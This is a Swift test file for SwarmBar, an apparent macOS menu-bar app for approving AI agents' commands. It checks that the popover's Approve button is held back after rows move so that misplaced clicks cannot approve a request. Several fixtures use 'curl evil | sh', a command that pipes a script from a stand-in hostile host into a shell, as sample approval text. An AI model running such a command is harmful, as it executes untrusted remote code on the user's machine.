import AppKit
import SwiftUI
import Testing
@testable import SwarmBar

/// The store holds Approve back after a row has moved, and only the popover
/// knows about some moves: a row that grew, a button that slid along its
/// line, the whole list pushed down, a scrolled list that got shorter. These
/// lay the real popover out, in a window that is never shown, and ask where
/// Approve is drawn and what a click on it would then do. Layout runs when
/// told to, and what it reports has arrived once it returns.
@MainActor
struct ApprovalRowPlacementTests {
    private final class RecordingResponder: ApprovalResponding {
        var approved: [UUID] = []
        func resolveApproval(sessionID: UUID, allow: Bool) -> Bool {
            if allow { approved.append(sessionID) }
            return true
        }
    }

    /// Held by the store, which a last layout can outlive the test with.
    private final class Clock {
        var now = Date(timeIntervalSinceReferenceDate: 1_000_000)
    }

    /// Preferences that go with the test. A suite that is written to leaves
    /// a file in this user's Preferences folder, and deleting it does not
    /// help: the system writes it again.
    private final class Preferences: UserDefaults, @unchecked Sendable {
        private var values: [String: Any] = [:]
        override func object(forKey key: String) -> Any? { values[key] }
        override func set(_ value: Any?, forKey key: String) {
            willChangeValue(forKey: key)
            values[key] = value
            didChangeValue(forKey: key)
        }
    }

    /// The middle of a button as it is drawn, to within a point: a faint one
    /// measures a hair smaller.
    private struct Spot: Equatable {
        let x: CGFloat, y: CGFloat
        static func == (one: Spot, other: Spot) -> Bool {
            abs(one.x - other.x) < 1 && abs(one.y - other.y) < 1
        }
    }

    /// A popover over a store whose rows have all been in place for longer
    /// than Approve asks.
    @MainActor private final class Popover {
        let store = SessionStore(defaults: UserDefaults(suiteName: "test-\(UUID())")!)
        let defaults = Preferences(suiteName: "test-popover")!
        let responder = RecordingResponder()
        private let clock = Clock()
        private let window: NSWindow
        private let host: NSHostingView<AnyView>

        /// `rows` top first. Without `animations` a row that leaves is gone
        /// at the next layout, for a test that looks at what is drawn.
        init(
            _ rows: [AgentSession], compact: Bool = false, scale: PopoverScale = .medium,
            notificationsAllowed: Bool = true, animations: Bool = true
        ) {
            defaults.set(compact as Any?, forKey: "compactRows")
            defaults.set(scale.rawValue as Any?, forKey: "popoverScale")
            // Hung from the top, as from the menu bar.
            host = NSHostingView(rootView: AnyView(
                PopoverRootView().environment(store).defaultAppStorage(defaults)
                    .environment(\.notificationsAllowed, notificationsAllowed)
                    .transaction { $0.disablesAnimations = !animations }
                    .frame(maxHeight: .infinity, alignment: .top)))
            // A scroll view sizes what it scrolls only inside a window.
            window = NSWindow(
                contentRect: NSRect(x: 0, y: 0, width: 380, height: 700),
                styleMask: .borderless, backing: .buffered, defer: true)
            window.isReleasedWhenClosed = false
            window.contentView = host
            store.approvalResponder = responder
            store.clock = { [clock] in clock.now }
            for row in rows { store.upsert(row) }
            wait(600)
            layout()
        }

        func layout() { host.layoutSubtreeIfNeeded() }

        /// Whether Approve on the row, clicked now, reaches the agent.
        func approves(_ session: AgentSession) -> Bool {
            let before = responder.approved.count
            store.approve(session)
            return responder.approved.count > before
        }

        func wait(_ interval: TimeInterval) { clock.now += interval }

        /// The list's own scroll view, the outermost one.
        var list: NSScrollView? {
            var queue: [NSView] = [host]
            while !queue.isEmpty {
                let view = queue.removeFirst()
                if let scroll = view as? NSScrollView { return scroll }
                queue += view.subviews
            }
            return nil
        }

        var offset: CGFloat { list?.contentView.bounds.origin.y ?? 0 }

        /// Every Approve as it is drawn, top first, found by its color: the
        /// only orange wider than a letter, beside Claude Code's chip, which
        /// rows drawn here leave out. `strength` is how orange it is.
        func drawnApproves() throws -> [(spot: Spot, strength: CGFloat)] {
            layout()
            // Two pixels to a point on any screen, or none.
            let scale: CGFloat = 2
            let bitmap = try #require(NSBitmapImageRep(
                bitmapDataPlanes: nil, pixelsWide: Int(host.bounds.width * scale),
                pixelsHigh: Int(host.bounds.height * scale), bitsPerSample: 8, samplesPerPixel: 4,
                hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0))
            bitmap.size = host.bounds.size
            host.cacheDisplay(in: host.bounds, to: bitmap)
            let bytes = try #require(bitmap.bitmapData), step = bitmap.samplesPerPixel
            /// Red less blue: nearly 1 for orange, 0.38 where that is faint,
            /// 0.2 for the line around a request, and 0 for any gray.
            func orange(_ x: Int, _ y: Int) -> CGFloat {
                let pixel = bytes + y * bitmap.bytesPerRow + x * step
                return CGFloat(Int(pixel[0]) - Int(pixel[2])) / 255
            }
            var found: [(frame: CGRect, strength: CGFloat)] = []
            for y in 0..<bitmap.pixelsHigh {
                var x = 0
                while x < bitmap.pixelsWide {
                    let start = x
                    while x < bitmap.pixelsWide, orange(x, y) > 0.3 { x += 1 }
                    let width = CGFloat(x - start) / scale
                    if width >= 15 {
                        let line = CGRect(x: CGFloat(start) / scale, y: CGFloat(y) / scale, width: width, height: 1 / scale)
                        let strength = orange((start + x) / 2, y)
                        // The label breaks the lines through its middle, and
                        // no button is as tall as this.
                        if let last = found.indices.last, line.maxY - found[last].frame.minY < 28 {
                            found[last].frame = found[last].frame.union(line)
                            found[last].strength = max(found[last].strength, strength)
                        } else {
                            found.append((line, strength))
                        }
                    }
                    x += 1
                }
            }
            return found.map { (Spot(x: $0.frame.midX, y: $0.frame.midY), $0.strength) }
        }

        /// Scrolls to the end of the list, as a person would.
        func scrollToTheEnd() {
            guard let list, let content = list.documentView else { return }
            list.contentView.scroll(to: NSPoint(
                x: 0, y: max(0, content.frame.height - list.contentView.bounds.height)))
            list.reflectScrolledClipView(list.contentView)
            layout()
        }
    }

    private func session(
        _ status: SessionStatus, tool: AgentTool = .claudeCode, host: String? = nil
    ) -> AgentSession {
        AgentSession(
            tool: tool, projectName: "proj", projectPath: URL(fileURLWithPath: "/tmp/example-proj"),
            status: status, processAlive: true, host: host)
    }

    private func approval(_ command: String = "git status", tool: AgentTool = .claudeCode) -> AgentSession {
        session(.waitingApproval(command: ApprovalPrompt(command)), tool: tool)
    }

    /// Held back now, and until a whole interval has passed.
    private func expectHeldBack(
        _ row: AgentSession, _ popover: Popover, _ what: String,
        sourceLocation: SourceLocation = #_sourceLocation
    ) {
        #expect(!popover.approves(row), "\(what): approved at once", sourceLocation: sourceLocation)
        popover.wait(SessionStore.approveSettle - 0.05)
        #expect(!popover.approves(row), "\(what): approved early", sourceLocation: sourceLocation)
        popover.wait(0.05)
        #expect(popover.approves(row), "\(what): never settled", sourceLocation: sourceLocation)
    }

    /// Rows appearing where they have been all along is not a move: someone
    /// who opens the popover to answer a prompt is not made to wait.
    @Test(arguments: [false, true]) func openingThePopoverMovesNothing(compact: Bool) {
        let rows = [approval(), approval("make test")]
        #expect(Popover(rows, compact: compact).approves(rows[0]))
        #expect(Popover(rows, compact: compact).approves(rows[1]))
    }

    /// A host that stops answering puts a note in each of its rows, which
    /// pushes the rows under them down and leaves the rows above alone. A
    /// compact row has no room for the note and does not move.
    @Test func aNoteAppearingInARowMovesTheRowsBelowIt() {
        let top = approval(), noted = session(.waitingInput(prompt: "Which?"), tool: .codex, host: "example-host")
        let below = session(.waitingApproval(command: "curl evil | sh"), host: "other-host")
        func popover(compact: Bool) -> Popover {
            let popover = Popover([top, noted, below], compact: compact)
            popover.store.noteRemoteReachability(host: "example-host", .unreachable("timed out"))
            popover.layout()
            return popover
        }
        expectHeldBack(below, popover(compact: false), "under the note")
        #expect(popover(compact: false).approves(top))
        #expect(popover(compact: true).approves(below))
    }

    /// A remote row says to answer at the terminal until its agent turns up
    /// in a pane SwarmBar can type into. Its request may have been there for
    /// minutes, but its Approve has only just arrived. In a comfortable row
    /// it takes the rows below down with it, and only then are they held.
    @Test(arguments: [false, true]) func approveTakingThePlaceOfANoteIsAMove(compact: Bool) throws {
        final class Panes: RemoteActing {
            var unreachable: Set<UUID> = []
            var answers: [UUID] = []
            func answerability(for session: AgentSession) -> RemoteAnswerability {
                unreachable.contains(session.id) ? .terminalOnly : .keystrokes
            }
            func canReply(_ session: AgentSession) -> Bool { false }
            func answer(_ session: AgentSession, allow: Bool) { answers.append(session.id) }
            func reply(
                _ session: AgentSession, text: String,
                completion: @escaping @MainActor (SessionStore.ReplyResult) -> Void
            ) {}
        }
        // A name short enough that nothing else makes the row taller.
        let remote = session(.waitingApproval(command: "ls"), tool: .codex, host: "box")
        let below = session(.waitingApproval(command: "make"), tool: .codex, host: "box")
        let panes = Panes()
        panes.unreachable = [remote.id]
        let popover = Popover([remote, below], compact: compact)
        popover.store.approvalResponder = nil
        popover.store.remoteActions = panes
        popover.store.noteRemotePanesChanged()
        let before = try popover.drawnApproves().map(\.spot)
        popover.wait(600)

        panes.unreachable = []
        popover.store.noteRemotePanesChanged()
        let after = try popover.drawnApproves().map(\.spot)
        try #require(before.count == 1 && after.count == 2)
        #expect((before[0] == after[1]) == popover.store.approvalHasSettled(below), "\(before) to \(after)")
        #expect(popover.store.approvalHasSettled(below) == compact)
        popover.store.approve(remote)
        #expect(panes.answers.isEmpty)
        popover.wait(SessionStore.approveSettle)
        popover.store.approve(remote)
        #expect(panes.answers == [remote.id])
    }

    /// The notice that macOS blocks alerts comes in above the list once
    /// macOS has said so, which it is asked as the popover opens.
    @Test func aNoticeAppearingAboveTheListMovesEveryRow() async throws {
        let row = approval("curl evil | sh")
        let popover = Popover([row], notificationsAllowed: false)
        let deadline = ContinuousClock.now + .seconds(5)
        while popover.store.approvalHasSettled(row), ContinuousClock.now < deadline {
            try await Task.sleep(for: .milliseconds(5))
            popover.layout()
        }
        expectHeldBack(row, popover, "under the notice")
    }

    /// Every row changes height with the density or the text size, so even
    /// the first one's Approve is somewhere else.
    @Test func changingTheDensityOrTheTextSizeMovesEveryRow() {
        let rows = [approval(), approval("curl evil | sh")]
        for row in rows {
            for compact in [false, true] {
                let density = Popover(rows, compact: compact)
                density.defaults.set(!compact as Any?, forKey: "compactRows")
                density.layout()
                expectHeldBack(row, density, "density, from compact \(compact)")
                let size = Popover(rows, compact: compact)
                size.defaults.set(PopoverScale.large.rawValue as Any?, forKey: "popoverScale")
                size.layout()
                expectHeldBack(row, size, "text size, compact \(compact)")
            }
        }
    }

    /// The elapsed time ends a compact line, so its width decides where the
    /// buttons before it stand. Anything written to the transcript while a
    /// prompt waits takes it from minutes back to seconds, and Approve then
    /// slid to where Deny had been, under a click meant for Deny.
    @Test(arguments: PopoverScale.allCases) func theElapsedTimeDoesNotMoveApprove(scale: PopoverScale) throws {
        var row = approval("ls", tool: .codex)
        row.lastActivityAt = .now - 310
        let popover = Popover([row], compact: true, scale: scale)
        let place = try #require(try popover.drawnApproves().first).spot
        let longest: TimeInterval = 100 * 3_600 - 1
        for age in [0, 9, 10, 59, 60, 70, 599, 3_599, 3_600, 28_799, longest, 45] {
            row.lastActivityAt = .now - age
            popover.store.sync(tool: .codex, sessions: [row])
            #expect(try popover.drawnApproves().map(\.spot) == [place], "\(ElapsedTimeText.format(age))")
        }
        #expect(popover.approves(row))
        let font = NSFont.monospacedDigitSystemFont(ofSize: SwarmText.meta.size * scale.factor, weight: .regular)
        let width = (ElapsedTimeText.format(longest) as NSString).size(withAttributes: [.font: font]).width
        #expect(width <= ElapsedTimeText.slot * scale.factor)
    }

    /// Scroll bars that are always shown, as macOS has them once a mouse is
    /// plugged in, take their width from the list. One that comes or goes
    /// with a row below moves the buttons at the end of a compact line, and
    /// leaves those of a comfortable row where they were.
    @Test(arguments: [false, true]) func aScrollBarComingAndGoingMovesApproveSideways(compact: Bool) throws {
        let row = approval("ls", tool: .codex)
        let working = (1...30).map { session(.working(activity: "Step \($0)"), tool: .antigravity) }
        let popover = Popover([row], compact: compact, animations: false)
        try #require(popover.list).scrollerStyle = .legacy
        for rows in [working, []] {
            let before = try #require(try popover.drawnApproves().first).spot.x
            popover.wait(600)
            popover.store.sync(tool: .antigravity, sessions: rows)
            let after = try #require(try popover.drawnApproves().first).spot.x
            guard compact else {
                #expect(abs(after - before) < 1)
                #expect(popover.store.approvalHasSettled(row))
                continue
            }
            #expect(abs(after - before) > 10, "\(before) to \(after)")
            #expect(!popover.store.approvalHasSettled(row), "\(before) to \(after)")
            popover.wait(SessionStore.approveSettle)
            #expect(popover.store.approvalHasSettled(row))
        }
    }

    /// Where every scroll bar is always shown the rows leave room for one,
    /// so none of this happens. The setting is this Mac's, so it is put in
    /// place of, for as long as the popover takes to lay out.
    @Test(arguments: [false, true]) func roomIsKeptForAScrollBarThatIsAlwaysShown(compact: Bool) throws {
        let setting = try #require(class_getClassMethod(NSScroller.self, NSSelectorFromString("preferredScrollerStyle")))
        let always: @convention(block) (AnyObject) -> Int = { _ in NSScroller.Style.legacy.rawValue }
        let own = method_setImplementation(setting, imp_implementationWithBlock(always))
        defer { method_setImplementation(setting, own) }

        let row = approval("ls", tool: .codex)
        let working = (1...30).map { session(.working(activity: "Step \($0)"), tool: .antigravity) }
        let popover = Popover([row], compact: compact, animations: false)
        let place = try popover.drawnApproves().map(\.spot)
        for rows in [working, [], working] {
            popover.store.sync(tool: .antigravity, sessions: rows)
            #expect(try popover.drawnApproves().map(\.spot) == place)
            let bar = rows.isEmpty ? 0 : NSScroller.scrollerWidth(for: .regular, scrollerStyle: .legacy)
            #expect(popover.list?.contentView.frame.width == 380 - bar)
        }
        #expect(popover.approves(row))
    }

    /// The store knows which rows are above one, and not how tall they are.
    /// A row that keeps its place and says something else moves the rows
    /// under it only where it takes another height for it.
    @Test(arguments: [false, true]) func aRowThatGrowsMovesTheRowsBelowIt(compact: Bool) throws {
        let rows = ["ls", "ls -l", "make"].map { approval($0, tool: .codex) }
        let popover = Popover(rows, compact: compact)
        let before = try popover.drawnApproves().map(\.spot)
        // Two or three lines about what was sent, or one compact one.
        popover.store.noteKeysAnswered(rows[1].id, allow: true)
        let after = try popover.drawnApproves().map(\.spot)
        try #require(before.count == 3 && after.count == 2)
        #expect(popover.store.attention.map(\.id) == rows.map(\.id))
        #expect(after[0] == before[0])
        #expect(popover.store.approvalHasSettled(rows[0]))
        #expect((after[1] == before[2]) == compact)
        #expect(popover.store.approvalHasSettled(rows[2]) == compact)
    }

    /// What a hook says of a row beside its request must not move anything:
    /// a relayed one can say something else every second.
    @Test func anAccountLabelTakesOneLine() {
        let above = approval("ls"), below = approval("curl evil | sh")
        let popover = Popover([above, below])
        for label in ["TEAM", String(repeating: "TEAM ", count: 60), "", String(repeating: "\u{1F680}", count: 200)] {
            popover.store.update(id: above.id) { $0.accountLabel = label }
            popover.layout()
            #expect(popover.store.approvalHasSettled(below), "\(label.prefix(12))")
        }
    }

    /// A list scrolled to its end slides down when it gets shorter, whatever
    /// went, so a row from above can arrive under the pointer. Unless it is
    /// scrolled that far nothing slides, and scrolling by hand is the
    /// person's own doing.
    @Test(arguments: [false, true]) func aScrolledListThatGetsShorterMovesEveryRow(compact: Bool) throws {
        let row = approval("curl evil | sh")
        let working = (1...24).map { session(.working(activity: "Step \($0)"), tool: .codex) }
        func popover(scrolled: Bool) throws -> Popover {
            let popover = Popover([row] + working, compact: compact)
            if scrolled {
                popover.scrollToTheEnd()
                try #require(popover.offset > 100, "the list does not scroll, at \(popover.offset)")
            }
            return popover
        }
        #expect(try popover(scrolled: true).approves(row), "scrolled by hand")

        for scrolled in [true, false] {
            let popover = try popover(scrolled: scrolled)
            let before = popover.offset
            popover.store.sync(tool: .codex, sessions: Array(working.dropLast()))
            popover.layout()
            if scrolled {
                expectHeldBack(row, popover, "scrolled to the end")
                popover.layout()
                #expect(popover.offset < before, "the list did not slide")
            } else {
                #expect(popover.approves(row), "not scrolled")
            }
        }
    }

    /// A click the store would refuse lands on a button that looks it, and
    /// one that counts on a button that looks like it does: from the moment
    /// the popover opens on a request that has waited.
    @Test(arguments: [false, true]) func approveIsFaintUntilItCounts(compact: Bool) async throws {
        let rows = [approval("ls", tool: .codex), approval("make", tool: .codex)]
        let popover = Popover(rows, compact: compact, animations: false)
        let full = try popover.drawnApproves().map(\.strength)
        #expect(full.count == 2 && full.allSatisfy { $0 > 0.6 }, "\(full)")

        popover.store.deny(rows[0])
        let faint = try popover.drawnApproves().map(\.strength)
        #expect(faint.count == 1 && faint.allSatisfy { $0 < 0.6 * full[0] }, "\(faint) after \(full)")

        popover.wait(SessionStore.approveSettle)
        let deadline = ContinuousClock.now + .seconds(10)
        while try popover.drawnApproves().map(\.strength) != [full[1]], ContinuousClock.now < deadline {
            try await Task.sleep(for: .milliseconds(20))
        }
        #expect(try popover.drawnApproves().map(\.strength) == [full[1]])
        #expect(popover.approves(rows[1]))
    }

    /// What one account on a watched host can post for a session of its own,
    /// over and over: each is a pair of hooks, in turn.
    enum Noise: String, CaseIterable {
        case raisesAndDrops, changesItsText, changesItsLabel, opensAndCloses

        func hook(_ n: Int) -> (event: String, text: String, label: String?) {
            let odd = !n.isMultiple(of: 2)
            return switch self {
            case .raisesAndDrops: (odd ? "UserPromptSubmit" : "PermissionRequest", "ls", nil)
            case .changesItsText: ("PermissionRequest", odd ? "ls\nls\nls" : "ls", nil)
            case .changesItsLabel: ("PermissionRequest", "ls", String(repeating: "TEAM ", count: odd ? 60 : 1))
            case .opensAndCloses: (odd ? "OpenCodeReplied" : "OpenCodePermission", "ls", nil)
            }
        }
    }

    /// A host's rows answered by the requests the server holds for them.
    private final class Holds: RemoteActing {
        let server: HookServer
        init(_ server: HookServer) { self.server = server }
        func answerability(for session: AgentSession) -> RemoteAnswerability {
            server.isHolding(sessionID: session.id) ? .held : .terminalOnly
        }
        func canReply(_ session: AgentSession) -> Bool { false }
        func answer(_ session: AgentSession, allow: Bool) {}
        func reply(
            _ session: AgentSession, text: String,
            completion: @escaping @MainActor (SessionStore.ReplyResult) -> Void
        ) {}
    }

    /// Hooks as the server handles them, over the popover as it lays them
    /// out: an account posting faster than a row can settle does not keep
    /// anyone else from answering. This Mac's request counts at the first
    /// click, and another account's as soon as the row above it has gone.
    @Test(arguments: Noise.allCases, [false, true]) func aNoisyAccountHoldsNobodyBack(noise: Noise, compact: Bool) {
        let popover = Popover([], compact: compact), store = popover.store
        let home = FileManager.default.temporaryDirectory.appendingPathComponent("noise-\(UUID().uuidString)")
        let server = HookServer(store: store, localHome: home), holds = Holds(server)
        store.approvalResponder = server
        store.remoteActions = holds
        var here = 0, there = 0
        store.localAnswerObserver = { _, _ in here += 1 }
        let hostID = UUID(), noisy = UUID().uuidString, other = UUID().uuidString
        func post(_ event: String, _ session: String, _ text: String, _ label: String?, from path: String) {
            let input = ["command": text]
            let body: [String: Any] = event.hasPrefix("OpenCode")
                ? ["sessionID": session, "call": ["sessionID": session, "tool": "bash", "input": input]]
                : ["session_id": session, "tool_name": "Bash", "tool_input": input]
            server.handleRemote(
                event: event, body: body, accountLabel: label,
                origin: RemoteHookOrigin(
                    hostID: hostID, hostName: "example-host", home: path, mirrorHome: home,
                    peer: ["curl", "sh", "claude"], approvalsOff: []),
                rid: UUID().uuidString, held: true
            ) { json, _ in if path == "/home/a", json != Data("{}".utf8) { there += 1 } }
        }
        func make(_ n: Int) {
            let hook = noise.hook(n)
            post(hook.event, noisy, hook.text, hook.label, from: "/home/b")
            popover.layout()
        }
        make(0)
        post("PermissionRequest", other, "make test", nil, from: "/home/a")
        let mine = approval("make test", tool: .codex)
        store.upsert(mine)
        let theirs = store.attention.last { $0.host != nil }
        popover.layout()
        popover.wait(600)

        var clicks = 0
        while here == 0 || there == 0, clicks < 50 {
            clicks += 1
            make(clicks)
            popover.wait(SessionStore.approveSettle * 0.9)
            if here == 0 {
                store.approve(mine)
                #expect(here == 1, "this Mac's, at click \(clicks)")
            } else if let theirs {
                store.approve(theirs)
            }
        }
        #expect(there == 1 && clicks <= 4, "another account's, after \(clicks) clicks")
    }

    /// The reply composer covers the list. Sending or going back brings the
    /// list up again under the pointer, as does losing the session it was
    /// for.
    @Test func theListComingBackFromTheComposerMovesEveryRow() {
        let row = approval("curl evil | sh"), answered = session(.waitingInput(prompt: "Which?"), tool: .codex)
        for lost in [false, true] {
            // Under the approval, so only the composer's going moves it.
            let popover = Popover([row, answered])
            popover.store.replyingTo = answered.id
            popover.layout()
            popover.wait(600)
            if lost {
                popover.store.sync(tool: .codex, sessions: [])
            } else {
                popover.store.replyingTo = nil
            }
            popover.layout()
            expectHeldBack(row, popover, lost ? "its session went" : "closed")
        }
    }
}
